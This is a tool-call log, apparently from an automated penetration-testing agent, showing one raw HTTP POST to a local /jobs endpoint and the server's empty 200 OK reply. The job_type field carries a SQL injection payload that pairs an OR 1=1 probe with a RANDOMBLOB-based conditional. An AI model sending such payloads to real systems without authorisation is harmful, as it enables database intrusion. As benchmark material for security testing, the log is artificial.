# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Call ID**: 3EQfgDudqBOMZsUzsjZfJfmMWg0

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
packet: |-
    POST /jobs HTTP/1.1
    Host: 127.0.0.1:8000
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.0.0 Safari/537.36
    Content-Type: application/json
    Content-Length: 96

    {"job_type": "\" OR 1=1 AND (SELECT CASE WHEN 1=2 THEN RANDOMBLOB(100000000) ELSE 1 END) -- \""}
redirect-times: 3
show-request: "yes"
timeout: 15
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:8000/jobs (https=false)
[info] request packet (317 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.0.0 Safari/537.36
Content-Type: application/json
Content-Length: 96

{"job_type": "\" OR 1=1 AND (SELECT CASE WHEN 1=2 THEN RANDOMBLOB(100000000) ELSE 1 END) -- \""}
[info] remote 127.0.0.1:8000 is open
[info] dns: 192ns, connect: 195.97µs, server: 1.865361ms, total: 2.49061ms
[info] response: HTTP/1.1 200 OK (body size: 2)
[info] request packet [size:317] saved to /home/djx/yakit-projects/temp/http-request-2778805358.txt
[info] response packet [size:126] saved to /home/djx/yakit-projects/temp/http-response-3809335992.txt
[info] response packet (126 bytes):
HTTP/1.1 200 OK
date: Sat, 30 May 2026 04:37:01 GMT
server: uvicorn
content-type: application/json
Content-Length: 2

[]
``````````

## STDERR

(empty)
